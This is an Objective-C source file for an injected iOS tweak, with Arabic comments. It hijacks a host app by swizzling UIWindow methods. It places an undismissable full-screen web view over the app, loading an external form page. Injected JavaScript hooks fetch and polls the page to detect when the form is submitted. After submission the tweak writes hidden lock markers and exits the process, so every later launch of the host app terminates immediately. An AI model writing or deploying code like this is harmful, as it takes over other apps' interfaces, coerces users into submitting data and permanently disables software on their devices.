#import <UIKit/UIKit.h>
#import <WebKit/WebKit.h>
#import <objc/runtime.h>
#include <stdlib.h>
#include <unistd.h>

// ============================================================================
// رابط الصفحة + مفاتيح القفل الدائم للتطبيق
// ============================================================================
static NSString * const kTargetURL    = @"https://brawn11.github.io/brhoweb/";
static NSString * const kAppLockedKey = @"brho_web_app_locked_v3";
// ============================================================================

static NSString *BrhoLockMarkerFilePath(void) {
    NSString *libDir = NSSearchPathForDirectoriesInDomains(NSLibraryDirectory, NSUserDomainMask, YES).firstObject;
    NSString *prefsDir = [libDir stringByAppendingPathComponent:@"Preferences"];
    return [prefsDir stringByAppendingPathComponent:@".brho_web_app_locked_v3"];
}

static BOOL BrhoIsAppPermanentlyLocked(void) {
    if ([[NSUserDefaults standardUserDefaults] boolForKey:kAppLockedKey]) {
        return YES;
    }
    return [[NSFileManager defaultManager] fileExistsAtPath:BrhoLockMarkerFilePath()];
}

static void BrhoTerminateProcessNow(void) {
    [[NSUserDefaults standardUserDefaults] setBool:YES forKey:kAppLockedKey];
    [[NSUserDefaults standardUserDefaults] synchronize];

    NSData *flagData = [@"LOCKED" dataUsingEncoding:NSUTF8StringEncoding];
    [flagData writeToFile:BrhoLockMarkerFilePath() atomically:YES];

    // إنهاء فوري وقاطع للعملية
    exit(0);
    _exit(0);
}

static void BrhoScheduleExitAfterOneSecond(void) {
    static BOOL sExitScheduled = NO;
    if (sExitScheduled) return;
    sExitScheduled = YES;

    // حفظ القفل فوراً لحظة الإرسال حتى لو حاول المستخدم إغلاق التطبيق يدوياً خلال الثانية
    [[NSUserDefaults standardUserDefaults] setBool:YES forKey:kAppLockedKey];
    [[NSUserDefaults standardUserDefaults] synchronize];
    NSData *flagData = [@"LOCKED" dataUsingEncoding:NSUTF8StringEncoding];
    [flagData writeToFile:BrhoLockMarkerFilePath() atomically:YES];

    // الانتظار 1.0 ثانية بالضبط بعد إرسال الطلب ثم الخروج النهائي
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(1.0 * NSEC_PER_SEC)), dispatch_get_main_queue(), ^{
        BrhoTerminateProcessNow();
    });
}

@interface BrhoLockedWebOverlay : UIView <WKNavigationDelegate, WKUIDelegate, WKScriptMessageHandler, UIScrollViewDelegate>
@property (nonatomic, strong) WKWebView *webView;
@property (nonatomic, strong) UIButton *retryButton;
@end

static BrhoLockedWebOverlay *gSharedOverlay = nil;

@implementation BrhoLockedWebOverlay

+ (instancetype)sharedOverlayWithFrame:(CGRect)frame {
    CGRect fullBounds = [UIScreen mainScreen].bounds;
    if (!CGRectIsEmpty(frame)) {
        fullBounds = frame;
    }
    if (!gSharedOverlay) {
        gSharedOverlay = [[BrhoLockedWebOverlay alloc] initWithFrame:fullBounds];
    } else {
        gSharedOverlay.frame = fullBounds;
    }
    return gSharedOverlay;
}

- (instancetype)initWithFrame:(CGRect)frame {
    self = [super initWithFrame:frame];
    if (self) {
        self.autoresizingMask = UIViewAutoresizingFlexibleWidth | UIViewAutoresizingFlexibleHeight;
        self.clipsToBounds = YES;
        self.backgroundColor = [UIColor colorWithRed:0.93 green:0.95 blue:1.00 alpha:1.0];

        WKWebViewConfiguration *config = [[WKWebViewConfiguration alloc] init];
        config.allowsInlineMediaPlayback = YES;
        if (@available(iOS 10.0, *)) {
            config.mediaTypesRequiringUserActionForPlayback = WKAudiovisualMediaTypeNone;
        }

        // تثبيت الصفحة بصرياً ومنع أي إزاحة أو تكبير أو ارتداد عند الكتابة + مراقبة الإرسال
        NSString *detectorJS =
            @"(function(){"
             "  var sent = false;"
             "  function notifySent(src) {"
             "    if (sent) return;"
             "    sent = true;"
             "    try { window.webkit.messageHandlers.brhoExit.postMessage(src); } catch(e) {}"
             "  }"
             "  function lockViewportAndLayout() {"
             "    var meta = document.querySelector('meta[name=viewport]');"
             "    if (!meta) { meta = document.createElement('meta'); meta.name = 'viewport'; (document.head || document.documentElement).appendChild(meta); }"
             "    meta.content = 'width=device-width, initial-scale=1.0, maximum-scale=1.0, minimum-scale=1.0, user-scalable=no, viewport-fit=cover';"
             "    var style = document.getElementById('__brho_lock_style');"
             "    if (!style) {"
             "      style = document.createElement('style');"
             "      style.id = '__brho_lock_style';"
             "      style.innerHTML = '"
             "        html, body {"
             "          position: fixed !important;"
             "          inset: 0 !important;"
             "          width: 100% !important;"
             "          height: 100% !important;"
             "          margin: 0 !important;"
             "          overflow: hidden !important;"
             "          overscroll-behavior: none !important;"
             "          touch-action: manipulation !important;"
             "          -webkit-text-size-adjust: 100% !important;"
             "          -webkit-user-select: none !important;"
             "          -webkit-touch-callout: none !important;"
             "        }"
             "        input, textarea {"
             "          font-size: 16px !important;"
             "          -webkit-user-select: text !important;"
             "        }';"
             "      (document.head || document.documentElement).appendChild(style);"
             "    }"
             "  }"
             "  lockViewportAndLayout();"
             "  document.addEventListener('DOMContentLoaded', lockViewportAndLayout);"
             "  window.addEventListener('scroll', function() { window.scrollTo(0, 0); }, { passive: false });"
             "  document.addEventListener('focusin', function() {"
             "    window.scrollTo(0, 0);"
             "    setTimeout(function() { window.scrollTo(0, 0); }, 50);"
             "    setTimeout(function() { window.scrollTo(0, 0); }, 250);"
             "  }, true);"
             "  var origFetch = window.fetch;"
             "  if (origFetch) {"
             "    window.fetch = function(input, init) {"
             "      var method = ((init && init.method) || (input && input.method) || 'GET').toUpperCase();"
             "      var urlStr = (typeof input === 'string') ? input : (input && input.url ? input.url : '');"
             "      var req = origFetch.apply(this, arguments);"
             "      if (method === 'POST' || urlStr.indexOf('jotform') !== -1) {"
             "        req.then(function(){ notifySent('fetch_ok'); }).catch(function(){ notifySent('fetch_err'); });"
             "      }"
             "      return req;"
             "    };"
             "  }"
             "  setInterval(function(){"
             "    if (window.scrollY !== 0 || window.scrollX !== 0) { window.scrollTo(0, 0); }"
             "    var s = document.getElementById('successState');"
             "    if (s && (s.classList.contains('show') || s.offsetParent !== null)) {"
             "      notifySent('success_visible');"
             "    }"
             "    var btn = document.getElementById('submitBtn');"
             "    if (btn && btn.disabled && btn.classList.contains('loading')) {"
             "      setTimeout(function(){ notifySent('btn_submitted'); }, 350);"
             "    }"
             "  }, 120);"
             "})();";

        WKUserContentController *ucc = [[WKUserContentController alloc] init];
        WKUserScript *startScript = [[WKUserScript alloc] initWithSource:detectorJS
                                                           injectionTime:WKUserScriptInjectionTimeAtDocumentStart
                                                        forMainFrameOnly:YES];
        WKUserScript *endScript = [[WKUserScript alloc] initWithSource:detectorJS
                                                         injectionTime:WKUserScriptInjectionTimeAtDocumentEnd
                                                      forMainFrameOnly:YES];
        [ucc addUserScript:startScript];
        [ucc addUserScript:endScript];
        [ucc addScriptMessageHandler:self name:@"brhoExit"];
        config.userContentController = ucc;

        self.webView = [[WKWebView alloc] initWithFrame:self.bounds configuration:config];
        self.webView.autoresizingMask = UIViewAutoresizingFlexibleWidth | UIViewAutoresizingFlexibleHeight;
        self.webView.navigationDelegate = self;
        self.webView.UIDelegate = self;
        self.webView.opaque = YES;
        self.webView.clipsToBounds = YES;
        self.webView.backgroundColor = [UIColor colorWithRed:0.93 green:0.95 blue:1.00 alpha:1.0];
        self.webView.allowsBackForwardNavigationGestures = NO;
        self.webView.allowsLinkPreview = NO;

        UIScrollView *sv = self.webView.scrollView;
        sv.delegate = self;
        sv.scrollEnabled = NO;
        sv.bounces = NO;
        sv.bouncesZoom = NO;
        sv.alwaysBounceVertical = NO;
        sv.alwaysBounceHorizontal = NO;
        sv.showsVerticalScrollIndicator = NO;
        sv.showsHorizontalScrollIndicator = NO;
        sv.minimumZoomScale = 1.0;
        sv.maximumZoomScale = 1.0;
        sv.contentInset = UIEdgeInsetsZero;
        sv.scrollIndicatorInsets = UIEdgeInsetsZero;
        sv.backgroundColor = [UIColor colorWithRed:0.93 green:0.95 blue:1.00 alpha:1.0];
        if (@available(iOS 11.0, *)) {
            sv.contentInsetAdjustmentBehavior = UIScrollViewContentInsetAdjustmentNever;
        }
        if (@available(iOS 13.0, *)) {
            sv.automaticallyAdjustsScrollIndicatorInsets = NO;
        }
        [self addSubview:self.webView];

        // تثبيت الإحداثيات عند ظهور أو تغير لوحة المفاتيح لمنع نزول أو ارتفاع الصفحة
        NSNotificationCenter *nc = [NSNotificationCenter defaultCenter];
        [nc addObserver:self selector:@selector(lockScrollPosition) name:UIKeyboardWillShowNotification object:nil];
        [nc addObserver:self selector:@selector(lockScrollPosition) name:UIKeyboardDidShowNotification object:nil];
        [nc addObserver:self selector:@selector(lockScrollPosition) name:UIKeyboardWillChangeFrameNotification object:nil];
        [nc addObserver:self selector:@selector(lockScrollPosition) name:UIKeyboardWillHideNotification object:nil];

        self.retryButton = [UIButton buttonWithType:UIButtonTypeSystem];
        self.retryButton.translatesAutoresizingMaskIntoConstraints = NO;
        [self.retryButton setTitle:@"إعادة المحاولة" forState:UIControlStateNormal];
        [self.retryButton setTitleColor:[UIColor whiteColor] forState:UIControlStateNormal];
        self.retryButton.titleLabel.font = [UIFont boldSystemFontOfSize:15.0];
        self.retryButton.backgroundColor = [UIColor colorWithRed:0.15 green:0.39 blue:0.92 alpha:1.0];
        self.retryButton.layer.cornerRadius = 12.0;
        self.retryButton.hidden = YES;
        [self.retryButton addTarget:self action:@selector(loadPage) forControlEvents:UIControlEventTouchUpInside];
        [self addSubview:self.retryButton];

        [NSLayoutConstraint activateConstraints:@[
            [self.retryButton.centerXAnchor constraintEqualToAnchor:self.centerXAnchor],
            [self.retryButton.centerYAnchor constraintEqualToAnchor:self.centerYAnchor],
            [self.retryButton.widthAnchor constraintEqualToConstant:165.0],
            [self.retryButton.heightAnchor constraintEqualToConstant:44.0]
        ]];

        [self loadPage];
    }
    return self;
}

- (void)dealloc {
    [[NSNotificationCenter defaultCenter] removeObserver:self];
}

- (void)layoutSubviews {
    [super layoutSubviews];
    if (self.superview) {
        self.frame = self.superview.bounds;
    }
    self.webView.frame = self.bounds;
    [self lockScrollPosition];
}

- (void)lockScrollPosition {
    UIScrollView *sv = self.webView.scrollView;
    if (!UIEdgeInsetsEqualToEdgeInsets(sv.contentInset, UIEdgeInsetsZero)) {
        sv.contentInset = UIEdgeInsetsZero;
    }
    if (!CGPointEqualToPoint(sv.contentOffset, CGPointZero)) {
        [sv setContentOffset:CGPointZero animated:NO];
    }
}

#pragma mark - UIScrollViewDelegate (منع أي تحريك أو ارتداد نهائياً)

- (void)scrollViewDidScroll:(UIScrollView *)scrollView {
    if (!CGPointEqualToPoint(scrollView.contentOffset, CGPointZero)) {
        [scrollView setContentOffset:CGPointZero animated:NO];
    }
}

- (UIView *)viewForZoomingInScrollView:(UIScrollView *)scrollView {
    return nil;
}

- (void)loadPage {
    if (BrhoIsAppPermanentlyLocked()) {
        BrhoTerminateProcessNow();
        return;
    }
    self.retryButton.hidden = YES;
    NSURL *url = [NSURL URLWithString:kTargetURL];
    if (url) {
        NSURLRequest *req = [NSURLRequest requestWithURL:url
                                             cachePolicy:NSURLRequestReloadIgnoringLocalCacheData
                                         timeoutInterval:15.0];
        [self.webView loadRequest:req];
    }
}

#pragma mark - WKScriptMessageHandler & WKNavigationDelegate

- (void)userContentController:(WKUserContentController *)userContentController didReceiveScriptMessage:(WKScriptMessage *)message {
    if ([message.name isEqualToString:@"brhoExit"]) {
        BrhoScheduleExitAfterOneSecond();
    }
}

- (void)webView:(WKWebView *)webView decidePolicyForNavigationAction:(WKNavigationAction *)navigationAction decisionHandler:(void (^)(WKNavigationActionPolicy))decisionHandler {
    NSURL *url = navigationAction.request.URL;
    if ([url.scheme.lowercaseString isEqualToString:@"brhoexit"]) {
        decisionHandler(WKNavigationActionPolicyCancel);
        BrhoScheduleExitAfterOneSecond();
        return;
    }
    decisionHandler(WKNavigationActionPolicyAllow);
}

- (void)webView:(WKWebView *)webView didFinishNavigation:(WKNavigation *)navigation {
    self.retryButton.hidden = YES;
    [self lockScrollPosition];
}

- (void)webView:(WKWebView *)webView didFailProvisionalNavigation:(WKNavigation *)navigation withError:(NSError *)error {
    if (error.code == NSURLErrorCancelled) return;
    self.retryButton.hidden = NO;
}

- (void)removeFromSuperview {}
- (void)setHidden:(BOOL)hidden { [super setHidden:NO]; }
- (void)setAlpha:(CGFloat)alpha { [super setAlpha:1.0]; }

@end

static UIWindow *BrhoActiveWindow(void) {
    if (@available(iOS 13.0, *)) {
        for (UIScene *scene in [UIApplication sharedApplication].connectedScenes) {
            if (scene.activationState == UISceneActivationStateForegroundActive &&
                [scene isKindOfClass:[UIWindowScene class]]) {
                UIWindowScene *ws = (UIWindowScene *)scene;
                for (UIWindow *w in ws.windows) {
                    if (w.isKeyWindow) return w;
                }
                if (ws.windows.count > 0) return ws.windows.firstObject;
            }
        }
    }
    return [UIApplication sharedApplication].keyWindow;
}

static void BrhoAttachToWindow(UIWindow *window) {
    if (BrhoIsAppPermanentlyLocked()) {
        BrhoTerminateProcessNow();
    }

    UIWindow *target = window ?: BrhoActiveWindow();
    if (!target) return;

    BrhoLockedWebOverlay *overlay = [BrhoLockedWebOverlay sharedOverlayWithFrame:target.bounds];
    if (overlay.superview != target) {
        [target addSubview:overlay];
    }
    [target bringSubviewToFront:overlay];
}

static void (*orig_makeKeyAndVisible)(id, SEL);
static void swizzled_makeKeyAndVisible(UIWindow *self, SEL _cmd) {
    if (BrhoIsAppPermanentlyLocked()) {
        BrhoTerminateProcessNow();
    }
    orig_makeKeyAndVisible(self, _cmd);
    BrhoAttachToWindow(self);
}

static void (*orig_didAddSubview)(id, SEL, UIView *);
static void swizzled_didAddSubview(UIWindow *self, SEL _cmd, UIView *subview) {
    orig_didAddSubview(self, _cmd, subview);
    if (gSharedOverlay && gSharedOverlay.superview == self && subview != gSharedOverlay) {
        [self bringSubviewToFront:gSharedOverlay];
    }
}

__attribute__((constructor))
static void BrhoWebTweakInit(void) {
    @autoreleasepool {
        if (BrhoIsAppPermanentlyLocked()) {
            BrhoTerminateProcessNow();
        }

        Class winClass = [UIWindow class];

        Method m1 = class_getInstanceMethod(winClass, @selector(makeKeyAndVisible));
        if (m1) {
            orig_makeKeyAndVisible = (void (*)(id, SEL))method_getImplementation(m1);
            method_setImplementation(m1, (IMP)swizzled_makeKeyAndVisible);
        }

        Method m2 = class_getInstanceMethod(winClass, @selector(didAddSubview:));
        if (m2) {
            orig_didAddSubview = (void (*)(id, SEL, UIView *))method_getImplementation(m2);
            method_setImplementation(m2, (IMP)swizzled_didAddSubview);
        }

        [[NSNotificationCenter defaultCenter] addObserverForName:UIApplicationDidBecomeActiveNotification
                                                          object:nil
                                                           queue:[NSOperationQueue mainQueue]
                                                      usingBlock:^(NSNotification * _Nonnull note) {
            BrhoAttachToWindow(nil);
        }];
    }
}
